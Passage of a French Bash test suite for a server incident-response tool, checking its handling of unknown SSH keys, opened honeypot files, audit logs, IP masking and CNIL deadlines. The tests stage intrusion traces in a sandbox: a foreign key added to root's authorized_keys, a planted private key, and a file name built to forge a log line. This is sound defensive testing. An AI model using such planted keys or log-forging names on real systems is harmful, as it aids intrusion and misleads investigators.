! dit "Il est peut-être encore là : coupe d'abord" || ko "deja_coupe : « coupe d'abord le site » après la coupure"
# acces (A12, B4, M7) : phrase de reconnaissance au tableau ; mot de passe SMTP une seule fois ;
# échéance CNIL datée ; plus de « données chiffrées » à reprendre (contradiction).
grep -q '^- phrase de reconnaissance' "$work/sortie" || ko "acces : phrase de reconnaissance absente du tableau"
[ "$(grep -c '^- .*SMTP' "$work/sortie")" = 1 ] || ko "acces : mot de passe SMTP $(grep -c '^- .*SMTP' "$work/sortie") fois"
grep -F CNIL "$work/sortie" | grep -c 'avant le' >/dev/null || ko "acces : échéance CNIL non datée"
! grep -qF 'données chiffrées' "$(trace_enquete)/enquete.txt" || ko "acces : « données chiffrées » à reprendre (contradiction)"
rm -rf "$work/etat" "$donnees/urgence"

# ssh_designee (I6, M5) : une clé désignée inconnue = compromission présumée (c) ; traces prises
# AVANT son retrait ; retrait proposé ensuite.
cp "$sys/root/.ssh/authorized_keys" "$work/ak.sauve"
printf 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIautre autre\n' >>"$sys/root/.ssh/authorized_keys"
modes_defaut
mode conteneurs marche
lancer '2\noui\noui\n' ssh-inconnue
dit "Tri : (c)" || ko "ssh_designee : pas (c) ($(grep -E 'Tri|Rien' "$work/sortie"))"
[ "$code" = 2 ] || ko "ssh_designee : code $code"
grep -qF 'AAAAIautre' "$(dossiers_traces | sed -n 1p)/cles.txt" 2>/dev/null || ko "ssh_designee : traces prises après le retrait (ou absentes)"
! grep -qF 'AAAAIautre' "$sys/root/.ssh/authorized_keys" || ko "ssh_designee : clé non retirée après « oui »"
# ssh_sans_fin_de_ligne : la dernière clé, sans saut de ligne, est listée, gardée au retrait d'une
# autre, et dite par l'enquête.
rm -rf "$work/etat" "$donnees/urgence"
printf 'ssh-ed25519 AAAAIautre autre\nssh-ed25519 AAAAIderniere derniere' >"$sys/root/.ssh/authorized_keys"
lancer '1\noui\noui\n' ssh-inconnue
dit "  2. /root/.ssh/authorized_keys" || ko "ssh_sans_fin_de_ligne : dernière clé non listée"
[ "$(cat "$sys/root/.ssh/authorized_keys")" = "ssh-ed25519 AAAAIderniere derniere" ] || ko "ssh_sans_fin_de_ligne : dernière clé perdue au retrait"
rm -rf "$work/etat" "$donnees/urgence"
printf 'ssh-ed25519 AAAAIderniere derniere' >"$sys/root/.ssh/authorized_keys"
SHH_URGENCE_SSHKEYGEN='false' lancer 'oui\n' enquete
grep -qF 'AAAAIderniere' "$(trace_enquete)/enquete.txt" || ko "ssh_sans_fin_de_ligne : clé absente de l'enquête"
# ssh_sans_traces : traces refusées : le retrait (qui perdrait la preuve) n'est pas proposé.
rm -rf "$work/etat" "$donnees/urgence"
printf 'ssh-ed25519 AAAAIautre autre\nssh-ed25519 AAAAIderniere derniere\n' >"$sys/root/.ssh/authorized_keys"
lancer '1\nnon\noui\n' ssh-inconnue
grep -qF 'AAAAIautre' "$sys/root/.ssh/authorized_keys" || ko "ssh_sans_traces : clé retirée sans traces"
dit "Retrait de la clé NON proposé" || ko "ssh_sans_traces : raison non dite"
cp "$work/ak.sauve" "$sys/root/.ssh/authorized_keys"
rm -rf "$work/etat" "$donnees/urgence"

# echeance_cnil : la date de la découverte ne recule pas quand la commande est relancée.
decouverte=$(($(date +%s) - 2 * 86400))
mkdir -p "$work/etat"
printf '%s\n' "$decouverte" >"$work/etat/compromission"
modes_defaut
mode integ c
lancer '\n' integrite
[ "$(cat "$work/etat/compromission")" = "$decouverte" ] || ko "echeance_cnil : date de la découverte réécrite"
[ "$(cat "$donnees/urgence/compromission")" = "$decouverte" ] || ko "echeance_cnil : autre date notée sur le volume"
dit "avant le $(date -d "@$((decouverte + 72 * 3600))" '+%d/%m à %H:%M')" || ko "echeance_cnil : $(grep CNIL "$work/sortie")"
rm -rf "$work/etat" "$donnees/urgence"

# systeme_echec : mises à jour en échec : dit, code 1.
modes_defaut
SHH_URGENCE_APT="$work/sim-apt \"\$@\"" lancer 'oui\n' systeme
if ! { dit "Mises à jour en ÉCHEC" && [ "$code" = 1 ]; }; then ko "systeme_echec : code $code, échec non dit"; fi

# noms_pieges : un nom avec un saut de ligne n'invente pas de ligne ; une date hors du calendrier
# ne décale pas les suivantes.
modes_defaut
mkdir -p "$sys/tmp/x"$'\n'"1700000000 1 1 644 /tmp"
printf 'x\n' >"$sys/tmp/x"$'\n'"1700000000 1 1 644 /tmp/invente"
lancer 'oui\n' enquete
fm=$(trace_enquete)/fichiers-modifies.txt
! grep -qF 'invente' "$fm" || ko "noms_pieges : ligne inventée"
grep -qF '/tmp/(nom avec un saut de ligne)' "$fm" || ko "noms_pieges : nom avec saut de ligne non dit"
rm -rf "$sys/tmp/x"$'\n'* "$donnees/urgence"
n=$(date +%s)
SHH_URGENCE_FIND="printf '%s\n' '9e18 9e18 $n 644 $sys/tmp/lointain' '$n $n $n 644 $sys/tmp/apres'" lancer 'oui\n' enquete
grep -qE "^$(date -u -d "@$n" '+%Y-%m-%d %H:%M:%S') UTC .*/tmp/apres" "$(trace_enquete)/fichiers-modifies.txt" || ko "noms_pieges : dates décalées ($(cat "$(trace_enquete)/fichiers-modifies.txt"))"
rm -rf "$donnees/urgence"

# fenetre_piege (A10) : piège ouvert, rien de modifié (le contrôle lancé par urgence.sh avance
# dernier-ok à maintenant) : la fenêtre part du plus ancien de dernier-ok d'AVANT le contrôle, de
# l'ouverture du piège et de la première connexion d'une clé apparue dans le registre ; l'ouverture
# du piège est dans la chronologie, la porte est la clé SSH.
printf '%s debian SHA256:connueconnueconnueconnueconnueconnueconnue0\n%s debian SHA256:inconnueinconnueinconnueinconnueinconnue00\n' \
	$((maintenant - 20 * 86400)) "$t2" >"$sys/var/lib/shhdrop-ssh/connexions"
printf '%s\n' "$maintenant" >"$sys/var/lib/shhdrop-integrite/dernier-ok"
modes_defaut
mkdir -p "$work/etat"
printf '%s 1 %s\n' "$t6" "$t6" >"$work/etat/piege"
lancer 'oui\n' integrite
e=$(trace_enquete)/enquete.txt
grep -qF "Porte probable : clé SSH" "$e" 2>/dev/null || ko "fenetre_piege : porte non trouvée ($(grep -F 'Porte probable' "$e" 2>/dev/null))"
section "$e" 1 | grep -F 'piège n°1' | grep -cF "$(date -u -d "@$t6" '+%Y-%m-%d %H:%M')" >/dev/null || ko "fenetre_piege : ouverture du piège absente de la chronologie"
rm -f "$sys/var/lib/shhdrop-integrite/dernier-ok"
rm -rf "$work/etat" "$donnees/urgence"

# cle_privee (APRÈS M5) : une clé privée déposée n'est jamais copiée dans les traces.
printf -- '-----BEGIN OPENSSH PRIVATE KEY-----\nAAAA\n-----END OPENSSH PRIVATE KEY-----\n' >"$sys/tmp/cle-volee"
lancer 'oui\n' enquete --depuis "$depuis"
t=$(trace_enquete)
! grep -rqF 'PRIVATE KEY' "$t" || ko "cle_privee : clé privée copiée dans les traces"
grep -qF 'clé privée' "$t/enquete.txt" 2>/dev/null || ko "cle_privee : non dit"
rm -f "$sys/tmp/cle-volee"
rm -rf "$donnees/urgence"

# journal_audit_debut (exercice C1) : le RÉSUMÉ dit depuis quand le journal d'audit remonte, et
# avertit quand la fenêtre commence avant (commandes plus anciennes perdues).
lancer 'oui\n' enquete --depuis "$depuis"
resume >"$work/resume"
grep -qF "journal d'audit disponible depuis $(date -u -d "@$t3" '+%Y-%m-%d %H:%M')" "$work/resume" || ko "journal_audit_debut : début du journal non dit ($(grep -i 'journal' "$work/resume" | head -n 2))"
grep -qF "plus anciennes perdues" "$work/resume" || ko "journal_audit_debut : perte des commandes plus anciennes non dite"
rm -rf "$donnees/urgence"

# aide_pas_suspect (exercice I2) : un piège lu par AIDE (exe /usr/bin/aide) lancé par un service ou
# par ta session n'est pas une trace suspecte (ni « depuis quand », ni visite) ; il reste dans la
# chronologie, marqué « contrôle d'intégrité ». Lancé par une autre session : suspect.
cp "$sys/run/shhdrop-audit/audit.log" "$work/audit.sauve"
ta=$((maintenant - 60 * 3600))
printf 'type=SYSCALL msg=audit(%s.1:500): arch=c000003e syscall=257 success=yes exit=3 auid=4294967295 uid=0 ses=4294967295 comm="aide" exe="/usr/bin/aide" key="piege"\ntype=PATH msg=audit(%s.1:500): item=0 name="/root/env.bak" inode=42 nametype=NORMAL\n' "$ta" "$ta" >>"$sys/run/shhdrop-audit/audit.log"
lancer 'oui\n' enquete --depuis "$depuis"
resume >"$work/resume"
! grep '^1\.' "$work/resume" | grep -cF "$(date -u -d "@$ta" '+%Y-%m-%d %H:%M')" >/dev/null || ko "aide_pas_suspect : lecture d'AIDE (service) prise pour l'intrus"
grep -F "$(date -u -d "@$ta" '+%Y-%m-%d %H:%M')" "$(trace_enquete)/enquete.txt" | grep -cF "contrôle d'intégrité" >/dev/null || ko "aide_pas_suspect : lecture d'AIDE absente de la chronologie ou non marquée"
rm -rf "$donnees/urgence"
cp "$work/audit.sauve" "$sys/run/shhdrop-audit/audit.log"
printf 'type=SYSCALL msg=audit(%s.1:501): arch=c000003e syscall=257 success=yes exit=3 auid=1000 uid=0 ses=77 tty=pts3 comm="aide" exe="/usr/bin/aide" key="piege"\ntype=PATH msg=audit(%s.1:501): item=0 name="/root/env.bak" inode=42 nametype=NORMAL\n' "$ta" "$ta" >>"$sys/run/shhdrop-audit/audit.log"
lancer 'oui\n' enquete --depuis "$depuis"
resume >"$work/resume"
grep '^1\.' "$work/resume" | grep -cF "$(date -u -d "@$ta" '+%Y-%m-%d %H:%M')" >/dev/null || ko "aide_pas_suspect : AIDE lancé par une autre session non suspect"
cp "$work/audit.sauve" "$sys/run/shhdrop-audit/audit.log"
rm -rf "$donnees/urgence"

# traces_incompletes (exercice I4) : une écriture des traces ratée (disque plein) : « TRACES
# INCOMPLÈTES », code non nul, jamais l'enquête dite réussie sans le dire. (Simulé : la copie du
# journal d'audit tombe sur un dossier.)
# shellcheck disable=SC2016 # développé par le simulateur, pas ici
SHH_URGENCE_FILE='mkdir -p "${3%/fichiers/*}/audit/audit.log"; echo data' lancer 'oui\n' enquete --depuis "$depuis"
dit "TRACES INCOMPLÈTES" || ko "traces_incompletes : non dit"
[ "$code" != 0 ] || ko "traces_incompletes : code 0"
grep -qF "audit/audit.log" "$work/sortie" || ko "traces_incompletes : fichier en cause non nommé"
rm -rf "$donnees/urgence"

# registre_absent (M11) : registre des connexions SSH absent : dit, sans erreur brute de bash.
mv "$sys/var/lib/shhdrop-ssh/connexions" "$work/connexions.sauve"
modes_defaut
lancer '\n' redemarre
! dit "No such file" || ko "registre_absent : erreur brute de bash"
dit "registre des connexions absent" || ko "registre_absent : non dit"
mv "$work/connexions.sauve" "$sys/var/lib/shhdrop-ssh/connexions"

# piege_ouvertures (lot L) : ouvertures comptées (piege-ouvertures « <nombre> <n°,n°> <dernière> »)
# sans drapeau « piege » : compromission présumée (c), numéros et nombre dits ; verrou dur.
modes_defaut
rm -rf "$work/etat" "$donnees/urgence"
mkdir -p "$work/etat"
printf '3 1,2 %s\n' "$t6" >"$work/etat/piege-ouvertures"
lancer '\n' integrite
dit "Tri : (c)" || ko "piege_ouvertures : pas (c) ($(grep -E 'Tri|Rien' "$work/sortie"))"
dit "pièges n°1,2" || ko "piege_ouvertures : numéros non dits"
dit "3 ouverture" || ko "piege_ouvertures : nombre non dit"
[ "$code" = 2 ] || ko "piege_ouvertures : code $code"
rm -rf "$donnees/urgence" "$work/etat/compromission"
date +%s >"$work/etat/couper-volontaire"
lancer 'oui\n' remettre
if ! { [ "$code" = 2 ] && ! appele "up -d"; }; then ko "piege_ouvertures : remettre non verrouillé (code $code)"; fi
rm -rf "$work/etat" "$donnees/urgence"
# pieges_pose (lot L) : pose en cours (drapeau pieges-pose de moins de 15 min) : rien n'est conclu
# (code 1, ni tri, ni compromission notée) ; plus ancien : ignoré.
modes_defaut
mode integ piege
mkdir -p "$work/etat"
date +%s >"$work/etat/pieges-pose"
lancer 'oui\n' integrite
dit "Pose des pièges en cours" || ko "pieges_pose : non dit"
if ! { [ "$code" = 1 ] && ! dit "Tri :" && [ ! -e "$work/etat/compromission" ]; }; then ko "pieges_pose : conclu pendant la pose (code $code)"; fi
echo $(($(date +%s) - 20 * 60)) >"$work/etat/pieges-pose"
lancer '\n' integrite
dit "Tri : (c)" || ko "pieges_pose : drapeau périmé (20 min) pris en compte"
rm -rf "$work/etat" "$donnees/urgence"
# pieges_poser : pieges.sh poser lance lui-même le contrôle d'intégrité : urgence.sh ne le refait pas.
modes_defaut
lancer 'oui\n' pieges poser
! appele "integrite verifier" || ko "pieges_poser : contrôle d'intégrité lancé deux fois"

# masquer_ip (A20) : adresses masquées ; numéros de version, « :: » seul et « std::string » gardés.
eval "$(sed -n '/^masquer_ip() {/,/^}/p' "$here/urgence.sh")"
for v in "paquet 1.2.3.4-1" "version 10.2.1" "a :: b" "std::string" "1.2.3.4.5" "noyau 6.1.0-28-amd64"; do
	r=$(printf '%s\n' "$v" | masquer_ip)
	[ "$r" = "$v" ] || ko "masquer_ip : « $v » changé en « $r »"
done
for v in "de 203.0.113.7:51234" "[::ffff:192.0.2.10]:443" "2001:db8::7 port" "fe80::1%eth0" "addr=198.51.100.23 x" "::1" \
	"2001:0db8:0000:0000:0000:0000:0000:0001" "203.0.113.7 198.51.100.2"; do
	r=$(printf '%s\n' "$v" | masquer_ip)
	if ! grep -qF '[IP masquée]' <<<"$r" || grep -qE '203\.0|192\.0\.2|db8|fe80|198\.51|::1' <<<"$r"; then ko "masquer_ip : « $v » → « $r »"; fi
done

# deverrouiller_verrou (A3) : avant cryptsetup, compromission notée ou piège ouvert : refus
# (code 2), renvoi à urgence.sh integrite, --force accepté avec un avertissement ; alerte
# audit-muet (auditd arrêté) : avertissement ; le site reste coupé pour
# tous ces signaux. Tutoiement.
v=$(sed -n '/^audit_muet_note() {/,/^}/p; /^verrou_signaux() {/,/^}/p' "$here/deverrouiller.sh")
if [ -z "$v" ]; then ko "deverrouiller : verrou_signaux absente"; else
	eval "$v"
	# shellcheck disable=SC2329 # appelée par verrou_signaux (eval)
	auditd_tourne() { return 1; }
	# shellcheck disable=SC2034 # lue par verrou_signaux et site_garde_coupe (deverrouiller.sh)
	racine=$donnees
	mkdir -p "$work/etat"
	[ -z "$(SHH_ALERTE_ETAT=$work/etat verrou_signaux)" ] || ko "deverrouiller : signal sans raison"
	for f in compromission:dur piege:dur piege-ouvertures:dur audit-muet:doux audit-muet-depuis:doux; do
		date +%s >"$work/etat/${f%:*}"
		SHH_ALERTE_ETAT=$work/etat verrou_signaux | grep -c "^${f#*:} " >/dev/null || ko "deverrouiller : ${f%:*} non classé « ${f#*:} »"
		SHH_ALERTE_ETAT=$work/etat site_garde_coupe || ko "deverrouiller : site remis malgré ${f%:*}"
		rm -f "$work/etat/${f%:*}"
	done
	mkdir -p "$work/secours"
	date +%s >"$work/secours/audit-muet-depuis"
	SHH_ALERTE_ETAT=$work/etat SHH_ALERTE_ETAT_SECOURS=$work/secours verrou_signaux | grep -c "^doux " >/dev/null || ko "deverrouiller : audit-muet-depuis du secours en mémoire ignoré"
	SHH_ALERTE_ETAT=$work/etat SHH_ALERTE_ETAT_SECOURS=$work/secours site_garde_coupe || ko "deverrouiller : site remis malgré audit-muet-depuis (secours)"
	rm -rf "$work/secours"
	date +%s >"$work/etat/audit-muet"
	auditd_tourne() { return 0; }
	[ -z "$(SHH_ALERTE_ETAT=$work/etat verrou_signaux)" ] || ko "deverrouiller : audit-muet périmé (auditd tourne) bloque"
	rm -rf "$work/etat"
fi
n_v=$(grep -n 'verrou_signaux)' "$here/deverrouiller.sh" | sed -n 1p | cut -d: -f1 || true)
n_c=$(grep -n 'cryptsetup open' "$here/deverrouiller.sh" | sed -n 1p | cut -d: -f1 || true)
if ! { [ -n "$n_v" ] && [ -n "$n_c" ] && [ "$n_v" -lt "$n_c" ]; }; then ko "deverrouiller : verrou absent ou après cryptsetup"; fi
grep -q 'exit 2' "$here/deverrouiller.sh" || ko "deverrouiller : refus sans code 2"
grep -qF -- '--force' "$here/deverrouiller.sh" || ko "deverrouiller : --force absent"
if grep -nE '\b([Vv]ous|[Vv]otre|[Vv]os|VOTRE|VOUS|[Tt]apez)\b' "$here/deverrouiller.sh"; then ko "deverrouiller : vouvoiement"; fi

# Rapports : 0600, dossier 0700, aucune IP ni secret dans aucun.
[ "$(stat -c %a "$work/rapports")" = 700 ] || ko "rapports : dossier en $(stat -c %a "$work/rapports")"
if find "$work/rapports" -type f ! -perm 600 | grep .; then ko "rapports : droits autres que 0600"; fi
! grep -rqF --exclude-dir='traces-*' "$IP" "$work/rapports" || ko "rapports : IP écrite"
! grep -rqF "SECRET-ESSAI" "$work/rapports" || ko "rapports : secret écrit"

if [ "$echec" = 0 ]; then echo "test-urgence : ok"; else exit 1; fi
